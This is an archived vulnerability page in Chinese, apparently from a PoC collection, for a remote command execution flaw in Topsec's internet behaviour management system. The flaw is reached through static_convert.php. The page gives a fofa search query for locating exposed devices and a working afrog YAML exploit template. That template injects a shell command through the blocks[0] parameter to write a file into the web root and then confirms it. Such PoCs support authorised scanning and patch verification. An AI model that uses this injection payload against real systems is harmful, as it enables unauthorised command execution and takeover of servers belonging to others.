---
title: 'topsec-topacm-rce: 天融信上网行为管理 RCE'
cve: ''
severity: 高危
type: ''
vendor: 天融信
product: 天融信上网行为管理
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/topsec-topacm-rce.yaml
biupoc_url: https://poc.biu.life/ti/oDiOh9wi_ubj5ZhOY-ZVx_1C5Lio6NRZ04I9cmqO-0f6N3tptXPspvy-R1x4Mv_mskg2hSFnFmchx2gEN-WZNnWcVinx3BUUQlgUzf8
references:
- https://github.com/gmh5225/CVE-2022-HW-POC/blob/main/%E5%A4%A9%E8%9E%8D%E4%BF%A1-%E4%B8%8A%E7%BD%91%E8%A1%8C%E4%B8%BA%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FRCE.md
- https://rivers.chaitin.cn/blog/cq70jnqp1rhtmlvvdpm0
- https://s4e.io/tools/topsec-topacm-remote-code-execution
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%A4%A9%E8%9E%8D%E4%BF%A1/%E5%A4%A9%E8%9E%8D%E4%BF%A1TOPSEC_static_convert%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://lmboke.com/archives/tian-rong-xin-topsec-static_convert-yuan-cheng-ming-ling-zhi-xing-lou-dong
- https://cn-sec.com/archives/2952486.html
- https://qkl.seebug.org/vuldb/ssvid-91628
- https://github.com/SleepingBag945/dddd
- https://stack.chaitin.com/techblog/detail/289
- https://blog.csdn.net/wintercc1219/article/details/136028029
---

# topsec-topacm-rce: 天融信上网行为管理 RCE

> 数据来源：[BiuPoC](https://poc.biu.life/ti/oDiOh9wi_ubj5ZhOY-ZVx_1C5Lio6NRZ04I9cmqO-0f6N3tptXPspvy-R1x4Mv_mskg2hSFnFmchx2gEN-WZNnWcVinx3BUUQlgUzf8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：天融信上网行为管理
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

天融信上网行为管理系统是天融信公司凭借多年来的安全产品研发经验，为满足各行各业进行网络行为管理和内容审计的专业产品。天融信上网行为管理系统存在命令执行漏洞，攻击者可利用该漏洞获取服务器控制权。fofa-query: app="天融信-上网行为管理系统"[已验证]

## PoC

```yaml
id: topsec-topacm-rce

info:
  name: 天融信上网行为管理 RCE
  author: daffainfo
  severity: critical
  verified: true
  description: |
    天融信上网行为管理系统是天融信公司凭借多年来的安全产品研发经验，为满足各行各业进行网络行为管理和内容审计的专业产品。天融信上网行为管理系统存在命令执行漏洞，攻击者可利用该漏洞获取服务器控制权。
    fofa-query: app="天融信-上网行为管理系统"[已验证]
  reference:
    - https://mp.weixin.qq.com/s/s_bv4k92Zz-kZFieKN2Qlg
    

set:
  r1: randomLowercase(20)
  r2: randomLowercase(20)
rules:
  r0:
    request:
      method: GET
      path: /view/IPV6/naborTable/static_convert.php?blocks[0]=||  echo '{{r2}}' >> /var/www/html/{{r1}}.txt%0A
    expression: response.status == 200 && response.body.bcontains(bytes(r1))
  r1:
    request:
      method: GET
      path: /{{r1}}.txt
    expression: response.status == 200 && response.body.bcontains(bytes(r2))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_topsec-topacm-rce-天融信上网行为管理-rce.yaml`](../../pocs/2025/2025_topsec-topacm-rce-天融信上网行为管理-rce.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/topsec-topacm-rce.yaml
- https://github.com/gmh5225/CVE-2022-HW-POC/blob/main/%E5%A4%A9%E8%9E%8D%E4%BF%A1-%E4%B8%8A%E7%BD%91%E8%A1%8C%E4%B8%BA%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FRCE.md
- https://rivers.chaitin.cn/blog/cq70jnqp1rhtmlvvdpm0
- https://s4e.io/tools/topsec-topacm-remote-code-execution
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%A4%A9%E8%9E%8D%E4%BF%A1/%E5%A4%A9%E8%9E%8D%E4%BF%A1TOPSEC_static_convert%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://lmboke.com/archives/tian-rong-xin-topsec-static_convert-yuan-cheng-ming-ling-zhi-xing-lou-dong
- https://cn-sec.com/archives/2952486.html
- https://qkl.seebug.org/vuldb/ssvid-91628
- https://github.com/SleepingBag945/dddd
- https://stack.chaitin.com/techblog/detail/289
- https://blog.csdn.net/wintercc1219/article/details/136028029
